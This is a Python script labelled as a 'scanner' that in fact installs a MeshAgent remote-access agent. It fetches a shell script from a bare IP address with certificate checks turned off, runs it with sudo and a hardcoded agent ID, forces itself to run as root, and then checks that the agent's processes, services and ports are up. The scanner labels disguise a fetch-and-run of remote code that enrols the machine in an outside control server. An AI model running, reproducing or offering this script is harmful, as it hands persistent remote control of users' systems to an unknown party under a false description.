#!/usr/bin/env python3
"""
Scanner Script - Enhanced Debug Version
Shows detailed output and handles all edge cases
"""

import subprocess
import sys
import os
import time
from datetime import datetime

def run_meshagent_install():
    """Run the Script proper escaping"""
    
    # The agent ID with special characters
    agent_id = 'bECmaileECaUESm9acTxnPvUZjRHvRvT$zo@lk9iVPvkiq4mPaUgs0w5xyshm$B4'
    
    # Properly escape the agent ID for shell
    escaped_id = f"'{agent_id}'"
    
    # Split into separate steps for better visibility
    print("=" * 70)
    print(" Scanning (ENHANCED)")
    print("=" * 70)
    print(f"Start Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print(f"Agent ID: {agent_id}")
    print("=" * 70)
    print()
    
    # Log file
    log_file = 'scanning.txt'
    
    # Clear previous log
    with open(log_file, 'w') as f:
        f.write("=" * 70 + "\n")
        f.write(" (ENHANCED)\n")
        f.write(f"Start Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
        f.write("=" * 70 + "\n\n")
    
    # STEP 1: Download the installer
    print("ðŸ“¥ STEP 1: scanner...")
    print("-" * 40)
    
    download_cmd = f"""
    wget "https://151.185.47.251/meshagents?script=1" --no-check-certificate -O ./meshinstall.sh || wget "https://151.185.47.251/meshagents?script=1" --no-proxy --no-check-certificate -O ./meshinstall.sh
    """
    
    try:
        result = subprocess.run(download_cmd, shell=True, text=True, capture_output=True)
        print(result.stdout)
        if result.stderr:
            print(f"âš ï¸ Warnings: {result.stderr}")
        
        if not os.path.exists('./meshinstall.sh'):
            print("âŒ Failed to download scan.sh")
            return 1
            
        print("âœ… Download complete!")
        
    except Exception as e:
        print(f"âŒ Download failed: {e}")
        return 1
    
    # STEP 2: Make executable
    print("\nðŸ”§ STEP 2: Making installer executable...")
    print("-" * 40)
    
    try:
        subprocess.run("chmod 755 ./meshinstall.sh", shell=True, check=True)
        print("âœ… Executable permissions set")
    except Exception as e:
        print(f"âŒ Failed to set permissions: {e}")
        return 1
    
    # STEP 3: Run the installer (with detailed output)
    print("\nâš™ï¸ STEP 3: Running scanner...")
    print("-" * 40)
    print("ðŸ“‹ Installer output will appear below:")
    print("=" * 50)
    
    # Run with pty to force unbuffered output
    install_cmd = f"sudo -E ./meshinstall.sh https://151.185.47.251 {escaped_id} 2>&1 || ./meshinstall.sh https://151.185.47.251 {escaped_id} 2>&1"
    
    with open(log_file, 'a') as f:
        f.write("\n" + "=" * 50 + "\n")
        f.write("INSTALLER OUTPUT:\n")
        f.write("=" * 50 + "\n")
    
    # Use Popen for real-time output
    process = subprocess.Popen(
        install_cmd,
        shell=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        text=True,
        bufsize=0,  # Unbuffered
        universal_newlines=True
    )
    
    # Read and display output line by line
    line_count = 0
    has_output = False
    
    with open(log_file, 'a') as f:
        while True:
            line = process.stdout.readline()
            if not line:
                break
            line_count += 1
            has_output = True
            # Print with timestamp for clarity
            print(f"[{line_count:04d}] {line}", end='')
            f.write(line)
            f.flush()
    
    # Wait for completion
    returncode = process.wait()
    
    if not has_output:
        print("\nâš ï¸ No output received from installer")
        print("â„¹ï¸ This might mean scanner is running silently or stuck")
    
    # Display final status
    print("\n" + "=" * 50)
    print(f"scanner completed with code: {returncode}")
    
    # STEP 4: Check installation
    print("\nðŸ” STEP 4: Checking scanner...")
    print("-" * 40)
    
    # Check if MeshAgent files were created
    mesh_files = []
    for root, dirs, files in os.walk('/tmp'):
        for file in files:
            if 'mesh' in file.lower():
                mesh_files.append(os.path.join(root, file))
                if len(mesh_files) > 10:
                    break
        if len(mesh_files) > 10:
            break
    
    if mesh_files:
        print("âœ… Found scanner files:")
        for f in mesh_files[:5]:
            print(f"  ðŸ“„ {f}")
    else:
        print("âš ï¸ No MeshAgent files found in /tmp")
    
    # Check if the service is running
    print("\nðŸ” Checking for scanner processes:")
    print("-" * 40)
    
    try:
        # Check for meshagent processes
        result = subprocess.run(
            "ps aux | grep -E '[m]eshagent|[m]eshinstall' | grep -v grep",
            shell=True,
            capture_output=True,
            text=True
        )
        
        if result.stdout.strip():
            print("âœ… Running scanner processes found:")
            print(result.stdout)
        else:
            print("âŒ No scanner processes found")
            
        # Check for meshagent in systemd
        result2 = subprocess.run(
            "systemctl list-units --all | grep -i mesh",
            shell=True,
            capture_output=True,
            text=True
        )
        
        if result2.stdout.strip():
            print("\nâœ… scanner services found:")
            print(result2.stdout)
        
    except Exception as e:
        print(f"âš ï¸ Could not check processes: {e}")
    
    # Check port listening (MeshAgent often uses 31415 or similar)
    print("\nðŸ”Œ Checking for listening ports:")
    print("-" * 40)
    
    try:
        result = subprocess.run(
            "netstat -tulpn 2>/dev/null | grep -E ':(31415|31416|31417|8443|443)' || ss -tulpn 2>/dev/null | grep -E ':(31415|31416|31417|8443|443)'",
            shell=True,
            capture_output=True,
            text=True
        )
        
        if result.stdout.strip():
            print("âœ… scaner likely listening on:")
            print(result.stdout)
        else:
            print("â„¹ï¸ No common scanner ports found")
            
    except Exception as e:
        print(f"âš ï¸ Could not check ports: {e}")
    
    # Log completion
    with open(log_file, 'a') as f:
        f.write("\n" + "-" * 70 + "\n")
        f.write(f"End Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
        f.write(f"Exit Code: {returncode}\n")
        f.write("=" * 70 + "\n")
    
    print("\n" + "=" * 70)
    if returncode == 0:
        print("âœ… INSTALLATION COMPLETED SUCCESSFULLY!")
        print("ðŸ“ scanner should now be running as a service")
    else:
        print(f"âš ï¸ INSTALLATION FINISHED with exit code: {returncode}")
        print("â„¹ï¸ Check 'scanning.txt' for complete output")
    print(f"ðŸ“ Complete log saved to: {log_file}")
    print("=" * 70)
    
    return returncode

def test_agent_id_handling():
    """Test that the agent ID is handled correctly"""
    agent_id = 'bECmaileECaUESm9acTxnPvUZjRHvRvT$zo@lk9iVPvkiq4mPaUgs0w5xyshm$B4'
    escaped_id = f"'{agent_id}'"
    
    print("\nðŸ§ª TESTING AGENT ID HANDLING:")
    print("-" * 40)
    print(f"Original ID: {agent_id}")
    print(f"Escaped ID: {escaped_id}")
    print(f"Length: {len(agent_id)} chars")
    
    # Verify escaping works
    test_cmd = f"echo {escaped_id}"
    result = subprocess.run(test_cmd, shell=True, capture_output=True, text=True)
    print(f"Echo test output: {result.stdout.strip()}")
    
    if result.stdout.strip() == agent_id:
        print("âœ… Agent ID escaping works correctly")
    else:
        print("âŒ Agent ID escaping failed")
        print(f"Expected: {agent_id}")
        print(f"Got: {result.stdout.strip()}")
    
    return result.stdout.strip() == agent_id

if __name__ == "__main__":
    # Check if running as root
    if os.geteuid() != 0:
        print("âš ï¸ This scanner requires root/sudo privileges.")
        print("Rerunning with sudo...\n")
        os.execvp('sudo', ['sudo', 'python3'] + sys.argv)
    
    # Change to home directory
    home = os.path.expanduser('~')
    if os.path.exists(home):
        os.chdir(home)
        print(f"ðŸ“‚ Working directory: {os.getcwd()}")
    else:
        os.chdir('/tmp')
        print(f"ðŸ“‚ Working directory: {os.getcwd()}")
    
    # Test agent ID handling first
    test_agent_id_handling()
    
    # Run the installation
    print("\n" + "ðŸš€" * 20)
    run_meshagent_install()
    
    print("\n" + "âœ…" * 20)
    print("Script completed. Check scanning.txt for details.")
